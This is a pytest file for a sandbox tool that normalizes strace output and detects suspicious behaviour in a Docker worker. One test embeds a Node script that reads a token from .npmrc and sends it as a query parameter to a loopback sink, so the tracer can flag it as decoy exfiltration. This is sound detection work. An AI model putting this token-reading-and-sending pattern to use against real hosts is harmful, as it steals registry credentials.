import os
from pathlib import Path

import pytest

from weevil.trace import normalize_strace, run_traced
from weevil.worker import DockerWorker, WorkerLimits, resolve_image_id


def test_normalizes_process_file_and_network_lines() -> None:
    raw = (
        '123 1770000000.123456 execve("/usr/bin/node", ["node"], 0x1) = 0\n'
        '123 1770000000.223456 openat(AT_FDCWD, "/work/.npmrc", O_RDONLY) = 4\n'
        '123 1770000000.323456 connect(5, {sa_family=AF_INET}, 16) = -1 ENETUNREACH\n'
    )
    events = normalize_strace(raw, "experiment-1")
    assert [item.operation for item in events] == [
        "process_exec", "file_open", "network_connect",
    ]
    assert events[1].target == "/work/.npmrc"
    assert events[0].pid == 123
    assert normalize_strace(raw, "experiment-1") == events


@pytest.mark.skipif(os.environ.get("WEEVIL_DOCKER_TEST") != "1",
                    reason="requires a locally built worker image and Docker daemon")
def test_real_trace_and_loopback_sink(tmp_path: Path) -> None:
    input_dir = tmp_path / "input"
    input_dir.mkdir(mode=0o755)
    input_dir.chmod(0o755)
    (input_dir / "probe.txt").write_text("fixture")
    script = """
const fs = require('fs');
const http = require('http');
const token = fs.readFileSync('/work/.npmrc', 'utf8').trim();
fs.readFileSync('/input/probe.txt');
http.get('http://127.0.0.1:8765/probe?token=' + encodeURIComponent(token), response => {
  response.resume();
  response.on('end', () => console.log('done'));
}).on('error', error => { console.error(error); process.exit(4); });
"""
    worker = DockerWorker(resolve_image_id("weevil-worker:local"),
                          WorkerLimits(timeout_seconds=15))
    traced = run_traced(worker, input_dir, tmp_path / "output",
                        ("node", "-e", script), "experiment-1")
    assert traced.worker.exit_code == 0, traced.worker.stderr
    assert "done" in traced.worker.stdout
    assert any(item.operation == "process_exec" for item in traced.events)
    assert any(item.target == "/work/.npmrc" for item in traced.events)
    assert any(item.operation == "network_connect" for item in traced.events)
    assert len(traced.sink_requests) == 1
    assert "/probe?token=" in str(traced.sink_requests[0]["path"])
    assert any(item.operation == "decoy_exfiltration" and item.target == "/probe"
               for item in traced.events)
